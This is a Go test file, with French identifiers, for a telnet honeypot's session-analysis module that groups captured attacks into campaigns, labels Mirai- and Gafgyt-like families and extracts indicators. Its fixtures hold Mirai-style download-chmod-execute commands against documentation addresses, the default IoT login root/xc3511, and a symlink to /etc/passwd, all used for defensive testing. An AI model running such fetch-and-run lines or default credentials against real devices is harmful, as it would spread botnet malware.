// SPDX-License-Identifier: LicenseRef-CMSD-1.0
// Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
// Source-Disclosed License — All rights reserved except as expressly granted.
// See LICENCE-CMSD-1.0.md for terms.

package analyse

import (
	"bytes"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/CyberMind-FR/secubox-deb/secubox-sas-telnet/internal/arriereplan/simule"
	"github.com/CyberMind-FR/secubox-deb/secubox-sas-telnet/internal/journal"
)

func capture(t *testing.T, id, src string, cmds ...string) []byte {
	t.Helper()
	var b bytes.Buffer
	j := journal.Nouveau(&b, id, 1<<20)
	j.Ecrire(journal.Evenement{Type: "debut", Src: src, Decor: "armv7"})
	j.Ecrire(journal.Evenement{Type: "login", Utilisateur: "root", MotDePasse: "xc3511", Accepte: true})
	sh := simule.Nouveau("armv7")
	for _, c := range cmds {
		r := sh.Executer(c)
		j.Ecrire(journal.Evenement{Type: "commande", Commande: c, Reponse: r.Sortie, IoC: r.IoC})
	}
	j.Ecrire(journal.Evenement{Type: "fin", Motif: "sortie"})
	return b.Bytes()
}

func TestRapportCampagnesFamillesIndicateurs(t *testing.T) {
	d := t.TempDir()
	mirai := func(ip, sonde string) []string {
		return []string{"enable", "system", "shell", "sh", "/bin/busybox " + sonde,
			"cd /tmp; wget http://" + ip + "/bins/mirai.arm7 -O dvrHelper; chmod 777 dvrHelper; ./dvrHelper telnet.loader"}
	}
	fich := map[string][]byte{
		"20261206T100000Z-000000000001.jsonl": capture(t, "s1", "203.0.113.5", mirai("192.0.2.10", "ECCHI")...),
		"20261206T100100Z-000000000002.jsonl": capture(t, "s2", "203.0.113.6", mirai("192.0.2.10", "OKAMI")...),
		"20261206T100200Z-000000000003.jsonl": capture(t, "s3", "198.51.100.9", "cd /tmp || cd /var/run || cd /mnt || cd /root || cd /; wget http://github.com/x/bins.sh; wget http://10.0.0.5/y"),
		"pas-un-nom.jsonl":                    []byte("{}"),
	}
	for n, b := range fich {
		if err := os.WriteFile(filepath.Join(d, n), b, 0o640); err != nil {
			t.Fatal(err)
		}
	}
	_ = os.Symlink("/etc/passwd", filepath.Join(d, "20261206T100300Z-000000000004.jsonl"))
	r := Construire(Dossier(d), nil)
	if len(r.Sessions) != 3 {
		t.Fatalf("sessions : %d", len(r.Sessions))
	}
	if r.Sessions[0].ID != "20261206T100200Z-000000000003" {
		t.Fatalf("identifiant tiré du contenu : %s", r.Sessions[0].ID)
	}
	if r.Sessions[2].Campagne != r.Sessions[1].Campagne || r.Sessions[0].Campagne == r.Sessions[1].Campagne {
		t.Fatal("regroupement en campagnes incorrect")
	}
	if !strings.HasPrefix(strings.Join(r.Sessions[1].Famille, ","), "ressemble à Mirai") {
		t.Fatalf("famille : %v", r.Sessions[1].Famille)
	}
	if !strings.Contains(strings.Join(r.Sessions[0].Famille, ","), "ressemble à Gafgyt") {
		t.Fatalf("famille : %v", r.Sessions[0].Famille)
	}
	etats := map[string]string{}
	for _, i := range r.Indicateurs {
		etats[i.Genre+" "+i.Valeur] = i.Etat + "/" + i.Raison
	}
	if etats["url http://192.0.2.10/bins/mirai.arm7"] != "propose/" || etats["ip 192.0.2.10"] != "propose/" {
		t.Fatalf("%v", etats)
	}
	if !strings.HasPrefix(etats["url http://github.com/x/bins.sh"], "ecarte/liste blanche") ||
		!strings.HasPrefix(etats["ip 10.0.0.5"], "ecarte/adresse non routable") ||
		!strings.HasPrefix(etats["hote github.com"], "ecarte") {
		t.Fatalf("%v", etats)
	}
}

func FuzzLire(f *testing.F) {
	f.Add([]byte(`{"type":"debut","session":"x","src":"1.2.3.4"}` + "\n" + `{"type":"commande","commande":"/bin/busybox AAAAA"}`))
	f.Fuzz(func(t *testing.T, b []byte) {
		s, err := Lire(bytes.NewReader(b))
		if err == nil && (len(s.Commandes) > 1000 || len(s.IoC) > 256 || len(s.Essais) > 16) {
			t.Fatal("bornes")
		}
	})
}

// Session réelle du 06/12 (adresse de documentation), TRONQUÉE : sans « fin », dernière ligne coupée.
// Une session en cours ou close sans fin doit figurer au rapport (#4397).
func TestSessionReelleTronqueeSansFin(t *testing.T) {
	jsonl := `{"t":"2026-12-06T07:23:43.9Z","session":"20261206T072343Z-ec99a6689f81","type":"debut","src":"198.51.100.7","src_port":52916,"decor":"armv7"}
{"t":"2026-12-06T07:23:44.3Z","session":"20261206T072343Z-ec99a6689f81","type":"login","utilisateur":"root","mot_de_passe":"xc3511","accepte":true}
{"t":"2026-12-06T07:23:44.4Z","session":"20261206T072343Z-ec99a6689f81","type":"commande","commande":"echo QZ9$((3+4))","reponse":"QZ97\r\n"}
{"t":"2026-12-06T07:23:45.0Z","session":"20261206T072343Z-ec99a6689f81","type":"comm`
	s, err := Lire(strings.NewReader(jsonl))
	if err != nil {
		t.Fatal(err)
	}
	if s.Terminee || !s.Accepte || len(s.Commandes) != 1 || s.Src != "198.51.100.7" {
		t.Fatalf("session mal lue : %+v", s)
	}
	r := Construire([]Session{*s}, func(string) bool { return false })
	if len(r.Sessions) != 1 {
		t.Fatalf("session sans fin écartée du rapport : %d", len(r.Sessions))
	}
}

// Session issue de l'hôte (source du pont du sas) : marquée test, hors campagnes et indicateurs (#4453).
func TestSessionDeLHoteEcartee(t *testing.T) {
	s, err := Lire(bytes.NewReader(capture(t, "20261206T055855Z-117da4ba9f65", "10.231.23.1", "wget http://192.0.2.9/x.arm7")))
	if err != nil {
		t.Fatal(err)
	}
	if !s.Test {
		t.Fatal("session de l'hôte non marquée test")
	}
	r := Construire([]Session{*s}, nil)
	if len(r.Sessions) != 1 || len(r.Indicateurs) != 0 || len(r.Campagnes) != 0 {
		t.Fatalf("session d'essai versée aux indicateurs : %+v", r)
	}
	p, _ := Lire(bytes.NewReader(capture(t, "20261206T072343Z-ec99a6689f81", "198.51.100.7", "echo x")))
	if p.Test {
		t.Fatal("source publique marquée test")
	}
}
